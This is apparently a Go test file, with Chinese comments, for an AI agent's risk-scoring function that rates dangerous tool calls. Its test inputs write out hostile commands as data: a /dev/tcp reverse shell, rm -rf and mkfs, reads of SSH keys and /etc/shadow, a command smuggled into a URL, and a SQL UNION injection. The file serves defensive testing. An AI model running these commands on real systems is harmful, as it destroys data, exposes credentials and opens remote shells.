package aiAgent

import (
	"os"
	"strings"
	"testing"
)

// R10：危险动作风险评分
func withRiskEnv(t *testing.T, on bool) {
	t.Helper()
	old, had := os.LookupEnv(envRiskScore)
	if on {
		os.Setenv(envRiskScore, "1")
	} else {
		os.Unsetenv(envRiskScore)
	}
	t.Cleanup(func() {
		if had {
			os.Setenv(envRiskScore, old)
		} else {
			os.Unsetenv(envRiskScore)
		}
	})
}

func TestRiskAssess(t *testing.T) {
	withRiskEnv(t, true)
	cases := []struct {
		tool, args string
		minScore   int
		reason     string
	}{
		{"http_request", `{"url":"http://a/?x=; rm -rf /tmp/x"}`, 60, "破坏性系统操作"},
		{"tcp_request", `{"addr":"1.2.3.4:80","hex":"62617368202d69","data":"bash -i >& /dev/tcp/1.1.1.1/4444 0>&1"}`, 70, "反弹 shell"},
		{"http_request", `{"url":"http://a/.env","method":"GET"}`, 40, "读取密钥/凭据"},
		{"file_write", `{"path":"/tmp/x.txt","content":"notes"}`, 30, "写入文件"},
		{"http_request", `{"url":"http://a/api/order/1","method":"DELETE"}`, 20, "写状态请求 DELETE"},
		{"http_request", `{"url":"http://a/?id=1 UNION SELECT username,password FROM users--"}`, 40, "SQL 写/读文件"},
	}
	for _, c := range cases {
		score, reasons := riskAssess(c.tool, c.args)
		if score < c.minScore {
			t.Errorf("%s %s: score=%d want>=%d reasons=%v", c.tool, c.args, score, c.minScore, reasons)
		}
		found := false
		for _, r := range reasons {
			if strings.Contains(r, c.reason) {
				found = true
			}
		}
		if !found {
			t.Errorf("%s %s: 应含理由「%s」，实际 %v", c.tool, c.args, c.reason, reasons)
		}
	}
	// 封顶 100；纯只读 GET 不得分
	if s, _ := riskAssess("tcp_request", `{"data":"rm -rf / ; mkfs /dev/sda ; bash -i ; sudo su ; cat ~/.ssh/id_rsa"}`); s != 100 {
		t.Errorf("应封顶 100，实际 %d", s)
	}
	if s, r := riskAssess("http_request", `{"url":"http://a/index.html","method":"GET"}`); s != 0 || len(r) != 0 {
		t.Errorf("只读 GET 应为 0 分：%d %v", s, r)
	}
	sum := riskSummary("http_request", `{"url":"http://a/?x=; cat /etc/shadow"}`)
	if !strings.HasPrefix(sum, "风险分 40（中）：读取密钥/凭据 +40") {
		t.Errorf("文案不符：%s", sum)
	}
	// 默认开（2026-12-20）：环境变量与配置都为空时仍评分
	t.Setenv("TSS_AI_RISK_SCORE", "")
	if s, _ := riskAssess("tcp_request", `{"data":"rm -rf /"}`); s < 60 {
		t.Errorf("默认应开启评分，实际 %d", s)
	}
	// 显式关闭
	t.Setenv("TSS_AI_RISK_SCORE", "0")
	if s, r := riskAssess("tcp_request", `{"data":"rm -rf /"}`); s != 0 || len(r) != 0 || riskSummary("tcp_request", "{}") != "" {
		t.Error("关闭后不应评分")
	}
}
